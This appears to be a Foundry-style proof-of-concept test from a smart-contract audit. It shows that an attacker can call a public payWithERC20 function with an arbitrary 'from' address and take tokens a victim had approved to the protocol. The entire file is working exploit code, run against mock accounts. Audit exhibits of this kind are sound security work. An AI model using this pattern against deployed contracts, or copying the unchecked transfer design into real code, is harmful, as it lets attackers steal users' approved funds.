// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9010_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE2);
        _victim(victim);
        _attacker(attacker);

        // Normal setup: victim holds tokens and approves the protocol to spend them.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Attacker abuses the public payWithERC20 with arbitrary from/to.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive victim funds");
    }
}
